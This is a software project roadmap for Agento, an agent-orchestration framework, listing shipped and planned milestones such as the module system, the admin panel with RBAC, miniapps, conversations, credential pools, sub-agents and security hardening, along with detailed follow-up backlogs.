# Roadmap

This document expands the roadmap preview in [`README.md`](README.md).

Agento is moving quickly. The list below is directional, not a promise, and priorities may shift as the framework matures and as we learn from real deployments.

The roadmap follows one principle: **the framework provides mechanics, Core defines meaning, and Modules deliver features.** One module equals one integration equals a complete package — channel, workflows, tools, knowledge, and config in a single directory, in the Magento spirit. Two constraints hold across every milestone: the **Python + Node.js split is a security boundary** (credential-handling toolbox code never mixes with agent-execution code), and **every change stays backward-compatible** — no big-bang rewrite, existing tests pass throughout.

Contributions are welcome. Bugs, docs, polish, and tightly scoped improvements are the easiest to merge. If you want to build something bigger, the best path is usually a **module** in `app/code/` — the whole point of the architecture is that a new integration is a directory, not a patch to the framework.

Status legend: ✅ shipped &nbsp;·&nbsp; 🟡 in progress &nbsp;·&nbsp; ⚪ planned

## Milestones

### ✅ Magento-style module system

The foundation. A `modules/` directory where each module carries a `module.json` manifest and `config.json` defaults, a 3-level config fallback (ENV → DB → config.json) shared across Python and Node.js, a scoped `core_config_data` table, cross-language AES-256 encryption, and dynamic tool loading in the toolbox. The CLI (`install`, `reindex`, `module:add/list/remove`, `config:set/get/list`) drives it all.

### ✅ Core contracts & module-driven registries

Hardcoded imports gave way to a module loader that scans manifests and populates every registry — channels, workflows, runtimes — from `module.json` declarations. Core modules (jira, claude, codex) became self-contained packages, the core-vs-user split (`src/agento/modules/` vs `app/code/`) mirrors Magento's `vendor/` vs `app/code/`, and the core protocols (Channel, Workflow, Runner, Publisher) live in `framework/contracts/`. Adding an integration is a directory; removing it cleanly removes its capabilities.

### ✅ Framework kernel & scoped configuration

The `CronConfig` god-object was decomposed so every module declares its own config schema in `module.json` and has it resolved through the same 3-level fallback — Python now matches the Node.js resolver exactly for the same field and fallback chain. Framework config (database, consumer) is separated from module config, and module load order is deterministic via Magento-style `sequence` and `order`.

### ✅ Event–observer system

A Magento-style event-observer layer lets modules react to system events without touching core code — a Slack module can observe `job_fail_after` and post a notification while the Jira module and consumer never learn Slack exists. Observers are declared in `events.json`, execute in deterministic order, and a failing observer never crashes job processing. This is what turns "a codebase with plugins" into "a platform with an ecosystem."

### ✅ Core module refactoring

All business logic moved out of the framework and into core modules — the framework `cli.py` now has zero imports from any module, and modules contribute their own CLI commands and auth strategies through `di.json`. Toolbox JavaScript is co-located with each module (`<module>/toolbox/`), so one module is a complete package across both languages.

### ✅ Module setup system

Modules contribute their own schema migrations (`sql/*.sql`), data patches (`data_patch.json`), and cron jobs (`cron.json`) from their own directory — no framework files touched. A single `setup:upgrade` command applies everything in dependency order, with `--dry-run` to preview all pending work grouped by type.

### ✅ Workspace & agent-view hierarchy

First-class `workspace` and `agent_view` scopes let one installation host many agent profiles with config inheritance (`agent_view` → `workspace` → `global`). Each agent_view can override model, personality, MCP servers, and tool bindings, and agento generates the native CLI config files (`.claude.json`, `.mcp.json`, `.codex/config.toml`) from resolved scoped config before every run — no more hand-edited workspace files.

### ✅ Concurrent agent-view execution pool

A bounded worker pool runs many jobs in parallel, mixing different agent_view profiles — a `developer` on Codex, a `team-leader` on Claude Opus, a `qa-tester` on Sonnet — at the same time. Each run gets an isolated working directory with freshly generated config, priority-ordered claiming (`priority DESC, created_at ASC`) keeps urgent work ahead of bulk QA, and a failing worker fails only its own job instead of taking down the consumer.

### ✅ Ingress identities & agent resolution

Inbound Outlook, Teams, and API traffic maps deterministically to the right agent_view through a module-extensible router registry. Routing is debuggable — matched router, candidates, chosen agent_view, and reasoning are logged and emitted as events — and ambiguity is always surfaced explicitly, never resolved silently.

### ✅ Composable workspace, skills & tools

CLI-managed control over what each agent_view can do: `tool:enable`/`tool:disable`, a skills module (`skill:sync/list/enable/disable`) backed by a registry, and pre-built materialized workspaces per agent_view (`workspace:build`) so the consumer copies a ready build instead of regenerating identical files on every run. Three independent deliverables, each disableable without breaking the system.

### ✅ Versioned artifacts

Generic versioned file/directory trees: mutable **drafts**, immutable **versions**, and an atomic
**current** pointer, backed by local Git that never surfaces in the public contract. Shipped as the
core module `versioned_artifacts` (eleven opt-in MCP tools covering the whole lifecycle; since
2026-10-11 list, history, make current and delete are the panel admin API, and only an agent
creates an artifact — DECISIONS.md D-MINIAPP-2), with a toolbox-only storage volume, per-`agent_view`
artifact allowlist, filesystem locking, crash recovery and a `versioned_artifact_audit` trail. A
separate `artifacts` container serves the published tree on loopback, and disabling the module makes
it answer 503. See
[docs/modules/versioned-artifacts.md](docs/modules/versioned-artifacts.md). Deferred: garbage
collection of Git objects (immutable versions and `audit-fallback.log` both grow without bound, though
materialized previews have a retention policy on by default via `serving/keep_versions`, `10`),
human-in-the-loop publication approval, an annotated tag object per version so a version carries its
own label, and multiple toolbox instances per `storage_root` — which needs a real distributed lock,
see DECISIONS.md.

### ✅ Sub-agents

The opt-in `subagent` module adds the `agent_run` and `agent_result` tools. A parent agent starts a
child job on its own agent_view, or on a view the operator lists in `subagent/allowed_agent_views`.
A child is a normal job row (`parent_job_id`, `depth`, max 3 levels), and the parent wakes when its
children end. The caller's identity comes from the toolbox capability, never from arguments. See
[docs/modules/subagent.md](docs/modules/subagent.md). Follow-ups are listed in
[Nested sub-agents](#-nested-sub-agents--follow-ups).

### 🟡 Developer experience & open-source polish

Getting a contributor from "I want to add a Slack integration" to a working module in under 30 minutes. The unified Python CLI, `doctor`, `init`, `make:module`, and `module:validate` are shipped; what remains is per-capability extension docs, architecture tests that enforce module boundaries in CI, and a log-safety audit before widening logging namespaces.

### 🟡 Event coverage & naming convention

The `{subject}_{verb}_{before|after}` naming convention is established, with event classes covering job, consumer, worker, agent_view, routing, config, setup, migration, mail and account lifecycles. Follow-ups for mail (D-MAIL-1): a layout per kind (invite, reset) in place of one shared layout; the recipient's display name (`user` has no name column, so `${recipient}` is the e-mail today); a branded layout for `app_monitor` alerts; a `mail_compose_before` seam only if a use case needs a change that a layout cannot give, and then with no access to the link or the address. Remaining events are added incrementally as later milestones introduce the features they describe (for example, tool-binding change events).

### 🟡 Composable workspace automation

Makes composable workspaces production-ready. Shipped: builds detect config drift and rebuild themselves at job-claim time (a checksum freshness check that supersedes the original dirty-flag design), and old builds are garbage-collected under a retention policy. Still pending: runtime-directory GC and a periodic `skill:sync` + `workspace:build --all` cron so skill-content changes are picked up on a schedule.

### ✅ Panel, RBAC and miniapps

E0 is the contract round for the user-facing platform: logging in, talking to an agent, running a
versioned miniapp, and letting that miniapp perform allowed toolbox operations — deterministically,
with no LLM in the path. The contracts were agreed on 2026-09-24 and the decisions are in
[DECISIONS.md](DECISIONS.md). The detailed PRDs are deliberately **not** in this repo; they sit
beside it, outside version control, as:

- `PRD-E1-toolbox-auth-and-tool-execution.md` — auth context v1, per-call authorization, one
  MCP/HTTP dispatcher (`POST /internal/tools/{name}:invoke`), transport rules, rollout order.
- `PRD-E1.5-platform-foundation.md` — extra scope inside E1: all Compose changes and the
  already-specified framework schema, front-loaded so the later epics stop colliding.
- `PRD-E2-admin-panel-rbac.md` — Web API, sessions, `admin`/`user` roles, the `web` and `proxy`
  Compose services, the panel/apps origin split.
- `PRD-E6-miniapps-va-artifacts.md` — the Miniapps module over Versioned Artifacts, launch pinning,
  proxy-subrequest file authorization, the SDK bridge, the Basic-auth share origin.

Order: **E1 (including E1.5) → then E2, E3–E5 and E6 in parallel → E7 (administration)**.

The original chain was E1 → E2 → E3–E5 → E6 → E7, but two of its links were collision hazards rather
than real dependencies: `docker/docker-compose.yml` is generated from shared templates, and framework
migrations are one global sequence, so every parallel track races for the next free number. E1.5 does both once, up front, in a single track; afterwards the epics touch disjoint
files. Module migrations are numbered per module, so an epic that puts its tables in its own module can
never collide with another's.

E1.5 deliberately stops short of schema for unspecified epics — the conversation model and the miniapp
manifest stay with E3–E5 and E6, because designing them before those epics exist buys a migration. E7
stays last regardless: it needs E2's RBAC enforcement, not just its tables.

The E1 core (PRD E1 §3–§8) is built; E1.5 is the next track: auth context v1, the `user_session`/`miniapp` profiles (invoke only, refused until E2/E6
install a source checker), one dispatcher with per-call checks and a `tool_invocation` audit row,
and header tokens on `/mcp`. See [docs/architecture/auth-context.md](docs/architecture/auth-context.md).

E2 shipped the panel API: users, sessions, `admin`/`user` roles with per-scope grants, per-call
`user_session` capabilities, and the launch exchange that authorizes files on the apps origin
([docs/architecture/panel.md](docs/architecture/panel.md)). Left out of E2:

- an admin-TUI users screen (the panel frontend shipped in E8, below);
- per-user grants (visibility is per role), and `operation` grants beyond `artifact.launch`;
- ~~custom admin-like roles~~: done 2026-10-11 — admin screens and their actions are grantable
  leaves (DECISIONS.md D-ADMIN-ACL-1). Follow-up: filter the Jobs and Agents lists per view for a
  role that is not admin (today a leaf shows every view);
- **renaming a role code**: only the label can change; the code is the key `user.role`,
  `role_grant.role` and the toolbox hold;
- a DB-backed login throttle (the current one is per process);
- rate limits for the launch redeem and `/internal/authz/app` (RULES.md SEC-12; see the zero-trust.md debt row);
- a sequence column for exact launch eviction order (`created_at` has 1 s precision);
- **per-run UID or container isolation (OPEN)**: until it exists, panel roles do not separate users
  from what a shell-capable agent can read on the shared mount
  ([docs/deployment/panel.md](docs/deployment/panel.md)).

E8 shipped the composable frontend: a static React panel served by `proxy`, the `@agento/ui`
components over one token source, the miniapp kit at `/_ui/<version>/` and the generated
`miniapp-ui` skill ([docs/development/frontend.md](docs/development/frontend.md)). It added no
backend route, so these gaps stay open, each needing a route first:

- **conversation messages are not paged**: the messages route answers the oldest 100 rows and takes
  no `after`, so a long thread shows only its start;
- **the owner conversation list is bounded, not paged**: one page plus the pin cap
  (`MAX_PINNED = 50`, D-CONV-PIN-1). A user who wants more pins, or a rail that loads more, needs a
  keyset cursor on the owner list like the channel list already has;
- **no module list for the panel**: there is no `GET /api/admin/modules`, so the navigation knows a
  module only through its own probe route (fail closed: a module with no GET route has no screen);
- ~~**no config screen**~~ — done 2026-10-02: the admin TUI screens are in the panel
  (`/api/admin/*`, [docs/architecture/panel.md](docs/architecture/panel.md#admin-screens)). Left
  TUI-only, each a follow-up:
  - **secret writes** (`obscure`, `toolbox_only`): no secret value goes to or from the browser
    (D-PANEL-ADMIN-1); needs a write-only route;
  - **`CONFIG__*` ENV visibility**: `web` reads the same `secrets.env` as `cron`, not `cron`'s own
    `environment:`, so the panel cannot show a value set only there;
  - **job replay and workspace build**: both run in the cron container; a panel button needs a
    queued request that cron picks up;
  - ~~**`local`-kind testers**~~ — done 2026-10-10: `web` runs a `local` tester in its own process;
  - **a `config_delete_after` event**: no remove path dispatches one (CLI, TUI, panel);
  - **kit `.ag-badge` in a narrow table cell**: like `StatusBadge`, it is cut to "S…" (`overflow:
    hidden` in a grid); the panel keeps its table badges whole at the cell (`whole()`), the kit needs
    `min-width: max-content` on both twins in a new kit version (UI-2, UI-3);
- **Config's row action is still a text button**: `Config.tsx`'s Actions cell renders
  `<Button variant="subtle">Edit</Button>` where UI-7 asks for an `IconAction`; every other admin
  table was converted on 2026-10-07;
- **no `job.succeeded` event**: a turn's success is read from the assistant message that follows it;
- **no snapshot watermark**: a REST snapshot carries no stream event id, so the panel refetches on
  every stream (re)open instead of resuming exactly;
- **the release must build the frontend**: CI and `release.yml` run `npm ci && npm run build`
  before `uv build`, and the wheel hook refuses a wheel without the panel.
- **artifact admin follow-ups** (2026-10-11, D-MINIAPP-2):
  - a version-to-version diff in the panel;
  - per-tool enablement decoupled from the agent (G2): enabling an action tool for a miniapp also
    gives it to the view's agent;
  - share auth in the panel (today only the cron `artifact:auth`);
  - artifact ownership that authorizes, not only scopes;
  - a per-workspace artifact list (`versioned_artifacts` is global);
  - ~~an acl on a `di.json` route, so a module handler does not check its own leaf~~ **Done
    2026-10-12** (D-ADMIN-ACL-2: every route names an `acl`, leaves in `acl.json`);
  - `service.init` keeps a `files` argument for test fixtures only; move the fixtures to a
    draft and remove it;
  - an index on `launch.artifact_code` (the delete revoke scans the table).

### 🟡 Conversations, history and chat (E3–E5)

The `conversation` module: threads, idempotent submission, executions, the durable
`conversation_event` log with cursor replay, SSE, `§4.5`'s unblock route, and the framework seams
those need — route registration, streaming responses, the pre-claim hook, the three execution
protocols and the delta sink, and the rate limiter. See
[docs/architecture/conversations.md](docs/architecture/conversations.md) and
[docs/modules/conversation.md](docs/modules/conversation.md).

Known gaps, each deliberate:

- **The open-cursor guarantee is withdrawn.** The PRD's earlier draft promised that any cursor a
  client ever held would still replay. `§10.1`'s age prune makes that unkeepable: a cursor at or
  below a thread's prune watermark is **expired**, answered `409 cursor_expired` on the replay route
  and as one `cursor_expired` SSE frame (before any event frame) on a reconnect. A client that sees
  it restarts from the newest page. History that has been pruned is gone, and saying so is the
  guarantee — silently serving the survivors as if they were the whole thread is not.
- **Backfill follow-ups** (D-CONV-BACKFILL-1). A transcript reader (`session_transcript`) for
  Codex and Pi: today their imported runs take the fallback (start, answer, end). The Outlook
  mail-conversation thread for an imported job: it gets its default thread, as a job with thread
  read off. The bare `before=<id>` timeline cursor (no `before_at`) is deprecated: remove it once
  every panel sends the pair (CODE-5).
- ~~**F14 — the Node job insert emits no event.**~~ — **done 2026-10-10.** `schedule.js` now wraps
  its dedupe, its `job` insert and a `job.queued` `job_event_outbox` row in one transaction, so a
  tool-scheduled follow-up is announced like every other turn. The thread itself was never missing:
  `link_execution` creates or reactivates it at claim time for every job, whatever the insert path.
  What stays open is narrower and unchanged: the Node path still cannot dispatch
  `job_publish_after` (EVT-2 — the toolbox has no event mechanism), and `schedule.js` remains the
  second write path to `job`, in another language, with its own dedupe. No module observes
  `job_publish_after` today, so nothing is missing a notification.
- **E9 left out (PRD `E9-conversations-deep-research-report.md`).** E9 shipped the live path:
  a `stream_event_mapper` per harness, channel threads for every non-panel job, the timeline
  route and the panel timeline ([docs/architecture/conversations.md](docs/architecture/conversations.md)).
  Deferred, each with its PRD section:
  - `SessionReader`: import of native session files (`~/.claude/projects`, codex rollouts, pi
    sessions), lazy backfill and "discover unmanaged sessions" ("Historical read-through
    fallback"). Runs before E9 keep their stored messages only.
  - Pi branch UI and the `native_parent_id` tree ("Pi branches").
  - Replay mode at 0.5×/1×/2× ("Replay").
  - Row virtualization past 100k events (the panel keeps at most 5000 loaded events).
  - Metrics and OpenTelemetry counters ("Observability").
  - Channel threads for non-admins through role grants, a `conversation:raw` permission split,
    and full-text search (D-E9-3 is a proposal the owner has not decided).
  - ~~Writing into a channel thread from the panel~~ — **done 2026-10-10.** A post into a channel
    thread publishes a `followup` job on the thread's own source and `external_ref`, with the
    operator's text as the job's `context`, gated by the `conversation.channel_write` ACL resource.
    The branch lives in `complete_pending`, so the route and `sweep_pending` share one publisher.
    An **admin's** today: the bullet above still holds, so a non-admin gets 404 on the read before
    the grant is consulted, and `conversation.channel_write` starts deciding when that opens.
  - Per-harness feature flags (disabling a module or shipping no mapper is the off switch today).
  - Long-polling: the REST poll stays the fallback.
- **E9 chat UX left out (2026-10-06).** The chat UX pass shipped token streaming for claude and pi
  (coalesced partials), the reasoning fragment, tool summaries, the status line, the
  `conversation.run_details` ACL resource and server titles. Left out:
  - A Stop button and edit-and-resend (they need the E7 stop request). ~~Regenerate~~ — **done
    2026-10-10**: `POST …/regenerate` re-asks a named user message as a new turn, with the caller's
    `client_message_id` as the retry identity.
  - Per-user grants (grants stay per role).
  - Lighter Markdown tables (they need `.ag-prose` and a new kit version).
  - Codex token streaming: `codex exec --json` sends no partial text.
  - ~~Deleting partial rows after a run~~ — **done 2026-10-10**: the finalizer deletes the
    attempt's `assistant.partial` / `reasoning.partial` events for every outcome, over the new
    `conversation_event(execution_id, kind)` index, and the delta sink refuses a partial whose
    execution is no longer `running` so a queued one cannot land after the cleanup.
  - Claude reasoning text: the claude CLI sends thinking blocks with empty text, so the panel
    shows "Thought" with no body until the CLI gives a way to show it.
- **The `§4.5` audit ordering is E7's.** The framework's audit writer must be called from inside
  `service.unblock()`'s transaction, not from an observer and not with module SQL.

E6 shipped the `miniapps` module: the strict `miniapp.json` manifest, operator activation,
launch pinning of the manifest and its actions, the `launch` auth source, single-use `miniapp`
capabilities with a tool ceiling, the `postMessage` SDK bridge, Basic-auth shares on one origin per
share, the strict one-parse apps path, and retention that keeps what a live launch pins
([docs/modules/miniapps.md](docs/modules/miniapps.md)). Left out of E6:

- a panel frontend that uses the bridge (the SDK ships as a library with tests);
- an `artifact:share` command separate from `artifact:auth` (setting Basic auth makes the share);
- a per-launch revoke when an approval changes (a live launch of an old version just loses its actions).

Per-app rights (D-MINIAPP-3) left out: a user picker on the app settings page (a member is added by
user name or role code); a per-user launch revoke (removing a member ends every live launch of the
app); icon upload; app categories and search.

### ⚪ Per-artifact origins for miniapps

The agreed E0 design puts every miniapp on **one shared apps origin**, separate from the panel
origin. That split is what stops agent-generated code from **reading** panel data — panel API responses, panel DOM, the
panel session cookie. It is not by itself write protection: sibling subdomains are same-site, so an apps page can still
*cause* a credentialed panel request. Blocking that needs separate CSRF controls (`Origin`/Fetch-Metadata checks, an
anti-CSRF token, no credentialed CORS), specified in the E2 PRD. What the split also does not give is isolation
**between** apps: same-origin script in one miniapp can read another's
DOM, storage and cached credentials. This is an accepted trade — one DNS name, one certificate —
and it holds only while every artifact reachable from a session is one that user could open anyway.

The upgrade is one origin per artifact (`<code>.apps.example.com` plus a wildcard certificate). It
is blocked on artifact codes becoming valid DNS labels: `ARTIFACT_CODE_RE` in
`src/agento/modules/versioned_artifacts/toolbox/paths.js` allows 64 characters and a trailing
hyphen, both illegal in a label. Until then app identity is path-derived, not host-derived. This
supersedes the "one origin per artifact" note at the end of the Versioned artifacts section, which
proposed the same fix for the sibling-read problem on the artifacts server itself.

### ⚪ Stale internal-caller-auth wording, to sweep when PR #42 merges

PR #42 (`AG-16`, toolbox east-west capability auth) closes the N5-2 gap where the toolbox took
`agent_view_id` from the caller. Several documents still describe the pre-#42 world. They are
**deliberately not corrected yet** — this branch does not contain #42's code, and editing them now
would make the repo describe code that is not here.

When #42 merges, run:

```bash
rg -i 'internal-caller[- ]auth|N5-2' src/ docs/ *.md
```

Deliberately no expected hit count: this very section matches the search, so any number written here is wrong as soon
as the surrounding text is edited. Read the hits. At the time of writing they are confined to `DECISIONS.md`,
`ROADMAP.md`, `docs/modules/github.md` and `docs/modules/bitbucket.md`. The edit rule differs by kind of text:
**current-state** prose is corrected in place; a **historical** decision entry is left standing and
given a `Superseded by` line — a decision log that rewrites its own past stops being evidence.

### 🟡 Admin API & Agent Studio

A minimal but real control plane so operators can create workspaces and agent_views, manage scoped config overrides, attach tools from the toolbox, and manage allowlists without hand-editing JSON or SQL. API-first and binding-based — the admin frontend is a client of the API, and the same DB source of truth backs API, CLI, and runtime.

### ⚪ Server grids — follow-ups

- Move the other growing grids (conversations, schedules' runs, tool invocations) to `web/grid.py`
  + `useGridParams` + `Pager` ([frontend.md](docs/development/frontend.md#server-grids)).
- Job retention: a sort the search index does not cover (duration, tokens, timestamps) scans
  `job`, about 0.5–1 s at 500 000 rows. A retention window bounds it.
- A miniapp kit twin of `Pager` (UI-3), when a miniapp needs a paged list.
- Remove the array form of `GET /api/admin/jobs` (no `page`) once no client sends it (CODE-5).

### ⚪ Credential broker / key vault

A dedicated broker service that owns secret storage: admin writes secrets, toolbox reads them with scoped broker tokens, and agent-execution runtimes never get direct vault access by default. Config stores secret references rather than raw values, and external backends like Azure Key Vault stay optional adapters, not MVP requirements.

### ⚪ Multi-language platform

The admin panel, the TUI and the agent output in more than one language. Today the panel and the
CLI speak English and the prompts that conversations and channels send to the agent are Polish
(`=== WĄTEK ===`, `Użytkownik`/`Asystent` in `modules/conversation/src/workflow.py`); the owner
keeps them Polish until this milestone (2026-10-06). Scope: message catalogues for the panel and
`system.json` labels, a per-user UI locale, and prompt templates per locale.

Done (2026-11-24): the panel part. Message catalogs per module (`i18n.json`), English and Polish
built in, language packs and overrides as modules, a per-user language (`user.ui_locale`) with the
instance default `admin/locale/language`, and an error `code` on every panel API refusal
([docs/development/i18n.md](docs/development/i18n.md)). Not done: the TUI and the CLI texts, the
texts of `tools[].fields` in `module.json`, and the prompt templates per locale. The agent's reply
language is the [Response locale policy](#-response-locale-policy) below.

### ⚪ Response locale policy

Per-workspace and per-agent_view control of the language agents reply in — `preserve_input_language` or `force_output_locale` — as part of effective agent configuration, without opaque pre-translation steps. Full admin and module i18n is explicitly a later nice-to-have, not part of this milestone.

### ✅ Credential pools

Group multiple tokens from the same provider into pools with capacity-based rotation and per-agent_view pool assignment, replacing direct per-provider token selection. `TokenResolver` stays the single extension point, so pool-aware selection needs no consumer changes.

AG-65 follow-ups:
- **Live e2e (owner):** startup refresh is probed with fake tokens (DECISIONS 2026-10-08). Run
  `AGENTO_E2E=1 uv run pytest tests/e2e/test_refresh_real_cli.py -v` with fresh credentials to
  confirm a real rotation is persisted for Claude and Codex.
- **Proactive refresh:** a scheduled tick that refreshes any enabled OAuth credential below the
  horizon, so jobs almost never meet a near-expiry credential.
- **`agento run`:** use `refresh_credentials` before an interactive run too.
### ⚪ SQL read-only scanner — follow-ups

- **PostgreSQL dollar-quoted strings.** The shared `isReadOnlySql` scanner does not lex `$$…$$` /
  `$tag$…$tag$`. No shipped adapter uses the `postgresql` dialect (only the example in
  `docs/tools/creating-an-adapter.md`); lex or refuse dollar quotes before one does.

### ⚪ Model check — follow-ups

The `agent_view/model` tester (DECISIONS.md 2026-10-07) runs from the panel **Test** button,
`config:test` and the TUI.

- **Run-time `ModelConfigError` for claude and codex.** Pi fails a run with a wrong model at once,
  with no retry. Claude and Codex do not yet classify a wrong-model answer the same way.
- **Live check of the Claude OAuth path.** Not verified: if `GET /v1/models/{id}` accepts a Claude
  subscription token. If it does not, the check answers `MODEL_CHECK_FAILED`.

### ⚪ Credential limits and panel re-login — follow-ups

Phases 3–4 of the panel improvements (DECISIONS.md 2026-10-04) shipped OAuth re-login and
limits. Still open:

- **Replace the API key of an existing credential from the panel.** A new key is added from the
  panel (AG-90); an existing credential's key is replaced only with
  `credential:register --with-api-key`.
- **`codex_access_token` (JWT) from the panel.** Registration from the panel takes OAuth and API
  key only; the JWT stays in the CLI.
- **Enable a disabled credential again from the panel.** A taken name of a disabled credential is
  refused with its id; there is no re-enable.
- **`token_limit` in the Add credential form.** The CLI sets it; the form does not.
- **Highlight or scroll to the new row after an add.** It needs a `DataTable` change in
  `packages/ui`.
- **`codex_access_token` limits.** `fetch_limits` covers Codex `oauth` only; an access-token
  credential stores "no data".
- **Post-run capture shares the release's commit.** `Consumer._finish_credential_lifecycle`
  persists a rotation, clears an auto quarantine and releases the lease in one commit, so a
  failed release loses a rotation whose old refresh token is spent. Commit the capture first,
  as `credential:limits` does (2026-10-15).
- **Live check of re-login.** The usage endpoints were checked live on 2026-10-05 (Claude and
  Codex OAuth, OpenRouter). A finished re-login is not: check that Claude writes its credentials
  into the temp `HOME` after a pasted code.

### ⚪ Editable schedules — follow-ups (AG-67)

- Drop `schedule.cron_expr` one release after AG-67.
- The toolbox does not dispatch `schedule_save_before`/`schedule_save_after` (Node has no
  events, EVT-2 gap): a tool create or update skips veto observers. A delete is not a gap; the
  tick dispatches `schedule_delete_after` when it finalizes the row.
- D-E9-3 generic sharing: `schedule_member` is scheduler-specific today.
- The toolbox `schedule_member: SELECT` grant is unused by the tools (OP-1 does not use
  members): use it or drop it.

### ⚪ Requester user link — follow-ups (D-IDENTITY-1 to D-IDENTITY-4)

- Run a job as the linked user, so the user's role grants limit the tools.
- A verified-email flag on `user`, so an e-mail link needs a proved address.
- A requester directory table, if `identity.requester_options` (a scan of `job`) gets slow.
- Remove `user:create` with a plain name (it warns today).
- A self-service mapping by the user (today an admin maps).

### ⚪ Harden CI runners (D-CI-1)

The CI tools accept that the agent runs code on CI runners (DECISIONS.md D-CI-1). To close channels 5
and (host files) 3 of that entry:

- Block egress from the self-hosted CI runner, except the hosts a build needs.
- No secrets on the runner host: the runner reads them per step from the vendor, never from files.
- Isolate each step (a fresh container or VM per run).
- Verify live the log redirect hosts and the slash-branch lookup of both CI modules (unverified on
  2026-12-28, see docs/modules/bitbucket.md and github.md).

### ✅ Toolbox-managed MCP gateway (release 1: remote servers)

Shipped: the `mcp_gateway` module (connectors, [docs/modules/mcp_gateway.md](docs/modules/mcp_gateway.md)).
The toolbox discovers the tools of a remote MCP server and serves them through its registry, every
call goes through the dispatcher, and direct MCP servers are removed
([zero-trust.md](docs/architecture/zero-trust.md#direct-mcp-servers-removed), DECISIONS.md D-MCP-GW-1).

### ⚪ Gateway stdio

A connector is a remote server only. A stdio server (a local command) is not supported, and the old
direct stdio entry is gone. Open work: where the process runs (never in the agent container), how its
environment and secrets are held in the toolbox, and a limit on its resources. It needs its own plan.

### ⚪ Tool labels — compatibility removal

One minor release after tool labels ship, remove together:

- the retained in-tree `tools/<name>/sensitive` keys in the modules' `config.json`;
- the `module:validate` equality check (`sensitive == "1"` exactly when `stub-in-test`) and the
  acceptance of the `sensitive` key in `_TOOL_DEFAULT_KEY`;
- the Python translation of `sensitive == "1"` to `stub-in-test` (`tool_catalog.default_labels`);
- the toolbox `defaultLabels` compatibility read of `sensitive`;
- the legacy-policy branch of the toolbox dispatcher.

### ⚪ Distribution & installation model

`agento install && agento up` should start a working system from pre-built, versioned images with no local Docker build. This decouples the lean cron image from the full agent sandbox, makes builds reproducible via lockfiles and digest-pinned base images, and separates the dev compose (bind-mounts, local builds) from the customer compose (GHCR images, data-only mounts). Independent of the other milestones — it can land in parallel with any of them.

### ⚪ Observability, telemetry & evals

Emit OpenTelemetry traces across the whole job flow — one `correlation_id`/`job_id` from ingress through runner execution, MCP tool calls, and HITL decisions — with Agento events mapped to spans. Telemetry ships as an optional module, not a hard core dependency, with any eval/observability backend (LangSmith, for example) as a pluggable exporter whose credentials stay in the cron/toolbox/collector and never reach the sandbox. Shipped base for evals: `agento run <agent_view> "<prompt>" --harness H --model M` runs one headless
prompt on any harness, model or credential without a config change, so the same prompt can run on many
models in parallel (see [docs/cli/run.md](docs/cli/run.md)); the same pin exists per job (`job:set-runtime`).
A handler-level test mode (a tool runs its own checks and stops before the outward call, so handler policy still runs) is deferred. Redirecting a test run's REST or DB endpoints would send the toolbox's real credentials to the new address: it needs operator-named mock targets (the JSON names, never gives, an address), no real credentials on a redirect, and a check in the toolbox itself. Next: an eval runner that loops over a dataset and a model matrix, and stores the scores. On top of the traces: build eval datasets from historical production jobs and run offline/online evals as a regression gate for prompts, policies, and routing before a release.

### ⚪ Dynamic harness/model/effort routing

Today an agent_view is statically bound to a harness, model, and effort. This adds an optional pre-execution assessment step that picks harness/model/effort per job from an ordered rule set (`When → Harness → Model → Effort`, with a mandatory default row), so simple jobs run cheap and hard ones get a more capable model. Delivered as an independent `dynamic_routing` module behind a `static`/`dynamic` switch, leaving the existing static binding as the default.

### 🟡 Job threads, handoffs & shared artifacts

Group related jobs into a thread so agents can collaborate the way people do: an agent does work locally, publishes it, and hands off to another agent for review, decision, or continuation, escalating to a human when they can't agree. The core primitive is a **handoff package** — intent, origin, a work summary, and an artifact manifest — that travels between agent_views, giving a thread a shared workspace and shared, runnable artifacts instead of isolated per-job directories.

The thread directory is in (DECISIONS.md D-THREAD-2: `_threads/<key>/shared` and `downloads/`).
Left out:

- **A `.part-*` dir in `downloads/`** that a toolbox crash leaves stays until `artifacts:prune`
  removes the thread dir.
- **Retention of `state/`**: the sessions of a view are kept for good (`artifacts:prune`
  never touches them), so `state/` grows with every session.
- **A "Shared files" panel tab** for a thread's `shared/` and `downloads/`.

### ⚪ Nested sub-agents — follow-ups

The `subagent` module (DECISIONS.md 2026-10-21, [docs/modules/subagent.md](docs/modules/subagent.md))
ships `agent_run` / `agent_result`: asynchronous child jobs, 3 levels, reads by the caller's line,
continuation by `job_id`, and the parent wake (`subagent/wake_parent`). Left out:

- **Job-tree view** in the admin jobs screen and the TUI (parent, children, status per node). The
  conversation timeline already nests each child as a card in its parent's turn.
- **Child cancellation.** A child is not cancelled when its parent ends or fails.
- **Idempotent spawn / dedupe.** Each `agent_run` call makes a new child (random key).
- **Synchronous wait.** No tool blocks until a child ends: the parent polls, or ends its turn and is
  woken (`wake_parent`).
- **A sweep for a missed wake.** The wake is published by an observer after the child's terminal
  commit; a consumer crash between the two loses it. A cron sweep would run `maybe_wake` over
  SUCCESS jobs that have children and no `subagent_wake:<id>` job, older than N minutes.
- **A bound on delegation rounds of a root line.** The cap is per job at depth 0, and a wake is a
  new depth-0 job with a fresh cap, so a root can delegate, be woken and delegate again with no
  limit on rounds (as with `schedule_followup` today). A per-thread round limit would close it.
- **Token and cost roll-up per tree.** Usage is per job only.
- **Context and artifact attachment.** The child gets the prompt only; no files or parent context.
- **Sandbox CLI wrapper** (`agento agent run`) for agents that call the CLI, not MCP.
- **A Python event for the Node-side job insert** (EVT-2 gap, same as `schedule_followup`): the
  child insert dispatches no `job_publish_after`; the `job.queued` outbox row is its only announcement.

### ⚪ Areas / selective module loading — parked

Explicitly parked. There is no current justification for selective module loading, and security boundaries stay enforced by process and container separation rather than area declarations. Revisit only if module count creates measurable overhead, deployments need materially different module subsets, or selective loading solves a proven security problem better than the existing boundaries.

### ⚪ Declarative schema (`db_schema.json`) — deferred

A future declarative alternative to imperative SQL migrations: a module declares its desired tables, columns, and indexes, and `setup:upgrade` converges the actual schema to match (Magento's `db_schema.xml` equivalent). Deferred until hand-writing sequential migrations becomes a maintenance burden, or third-party modules need schema portability across database versions.

---

## Engineering notes

The milestones above are the product view. The sections below are the living operational record behind them — principles the codebase holds itself to, and specific backlog items with owners and deadlines. They are intentionally more detailed than the roadmap itself.

### Anti-patterns to avoid

1. **Don't split integrations into typed micro-modules** — one `jira` module, not `channel-jira` + `tool-jira` + `workflow-jira`.
2. **Don't copy Magento's XML hell** — `module.json` is the only manifest; keep it simple.
3. **Don't build a DI container** — Python's import system plus constructor injection is enough.
